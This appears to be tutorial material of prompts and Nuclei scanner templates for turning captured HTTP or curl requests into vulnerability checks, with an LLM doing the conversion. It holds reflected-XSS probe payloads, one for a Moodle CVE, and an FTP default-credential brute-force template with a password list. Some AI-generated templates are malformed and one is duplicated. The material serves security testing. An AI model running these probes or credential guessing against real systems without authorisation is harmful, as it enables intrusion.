# Prompts

## Prompt 1: understanding how http matchers detect reflected

```text
http:
  - method: GET
    path:
      - "{{BaseURL}}/mod/lti/auth.php?redirect_uri=javascript:alert('{{randstr}}')"
 
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{{randstr}}'
          - '<form action="javascript:alert'
        condition: and
 
      - type: status
        status:
          - 200
 
      - type: word
        part: header
        words:
          - "text/html"
```

## Prompt 2: scanning individual and multiple targets with

```text
nano targets.txt
```

## Prompt 3: teaching an llm to convert raw

```text
Read this nuclei Template And remember it
 
I will paste Raw HTTP requests from Burp Suite repeater tab You need to make similar Nuclei YAML templates for me in future which are error-free
```

## Prompt 4: capturing a verified xss request from

```text
<script>alert(1)</script>
```

## Prompt 5: validating and running an ai generated

```text
name: testphp-vulnweb-artist-xss
template:
  - method: GET
    url: "{{BaseURL}}/artists.php?artist=<script>alert(1)</script>"
  - headers:
      Host: "target.example.com"
      Cache-Control: "max-age=0"
      Accept-Language: "en-GB,en;q=0.9"
      Upgrade-Insecure-Requests: "1"
      User-Agent: "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36"
      Accept: "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7"
      Accept-Encoding: "gzip, deflate, br"
      Connection: "keep-alive"
```

## Prompt 6: configuring an ai model to convert

```text
Read and understand the knowledge of Nuclei YAML templates thoroughly.
 
When a user gives you a HTTP request from the Burp Suite Repeater or anywhere, including a curl request, convert it into a Nuclei-compatible YML template.
```

## Prompt 7: configuring an ai model to convert

```text
name: Artist XSS Vuln
type: http
targets:
  - uri: "/artists.php"
    query-params:
      artist: '<script>alert(1)</script>'
http-headers:
  Host: "target.example.com"
  Cache-Control: "max-age=0"
  Accept-Language: "en-GB,en;q=0.9"
  Upgrade-Insecure-Requests: "1"
  User-Agent: "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/..."
  Accept: "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0."
  Accept-Encoding: "gzip, deflate, br"
  Connection: "keep-alive"
```

## Prompt 8: testing the generator and handling knowledge

```text
Generate a nuclei YML template in this one
```

## Prompt 9: converting curl requests into nuclei compatible

```text
Generate a Nuclei-compatible YAML template using this curl request.
```

# Templates

## Template 1: understanding how http matchers detect reflected

```yaml
id: moodle-xss
info:
  name: Moodle - Cross-Site Scripting
  author: hackergautam
  severity: medium
  description: Moodle 3.10 to 3.10.3, 3.9 to 3.9.6, 3.8 to 3.8.8, and earlier unsupported versions contain a cross-site scripting vulnerability.
  reference:
    - https://twitter.com/JacksonHHax/status/1391367064154042377
    - https://nvd.nist.gov/vuln/detail/CVE-2021-32478
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cve-id: CVE-2021-32478
    cwe-id: CWE-79
  metadata:
    max-request: 1
    tags: moodle,xss,intrusive
 
http:
  - method: GET
    path:
      - "{{BaseURL}}/mod/lti/auth.php?redirect_uri=javascript:alert('{{randstr}}')"
 
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "'{{randstr}}'"
          - '<form action="javascript:alert'
        condition: and
 
      - type: status
        status:
          - 200
 
      - type: word
        part: header
        words:
          - "text/html"
```

## Template 2: testing the generator and handling knowledge

```yaml
id: artist-xss
info:
  name: Artist XSS Vuln
  author: ramesh
  severity: medium

http:
  - method: GET
    path:
      - "{{BaseURL}}/artists.php?artist=<script>alert(1)</script>"

    headers:
      Cache-Control: "max-age=0"
      Accept-Language: "en-GB,en;q=0.9"
      Upgrade-Insecure-Requests: "1"
      User-Agent: "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36"
      Accept: "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7"
      Accept-Encoding: "gzip, deflate, br"
      Connection: "keep-alive"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<script>alert(1)</script>"

      - type: status
        status:
          - 200
id: artist-xss
info:
  name: Artist XSS Vuln
  author: ramesh
  severity: medium

http:
  - method: GET
    path:
      - "{{BaseURL}}/artists.php?artist=<script>alert(1)</script>"

    headers:
      Cache-Control: "max-age=0"
      Accept-Language: "en-GB,en;q=0.9"
      Upgrade-Insecure-Requests: "1"
      User-Agent: "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36"
      Accept: "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7"
      Accept-Encoding: "gzip, deflate, br"
      Connection: "keep-alive"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<script>alert(1)</script>"

      - type: status
        status:
          - 200
```

## Template 3: customizing generated template metadata through system

```yaml
id: id-parameter-xss
info:
  name: ID Parameter XSS Vuln
  author: ramesh
  severity: medium

http:
  - method: GET
    path:
      - "{{BaseURL}}/index.php?id=<script>alert(1)</script>"

    headers:
      Accept: "*/*"
      User-Agent: "curl/8.23.0"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<script>alert(1)</script>"

      - type: status
        status:
          - 200
```

## Template 4: following automated validation from contribution to

```yaml
id: ftp-weak-credentials
info:
  name: FTP Service - Credential Weakness
  author: h3h3qaq
  severity: high
  description: An FTP service was accessed with easily guessed credentials.
  reference:
    - https://docs.microsoft.com/en-us/iis/configuration/system.applicationhost/sites/sitedefaults/ftpserver/security/authentication/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N
    cvss-score: 8.5
  metadata:
    max-request: 13
  tags: network,ftp,default-login,service,tcp
 
tcp:
  - host:
      - "{{Hostname}}"
    port: 21
    read-size: 2048
    read-all: true
    attack: clusterbomb
    payloads:
      username:
        - admin
        - root
      password:
        - password
        - root
        - nas
        - guest
        - default
        - pass1
        - stingray
    inputs:
      - data: "USER {{username}}\r\n"
      - data: "PASS {{password}}\r\n"
    matchers:
      - type: word
        words:
          - "230 Login successful"
```
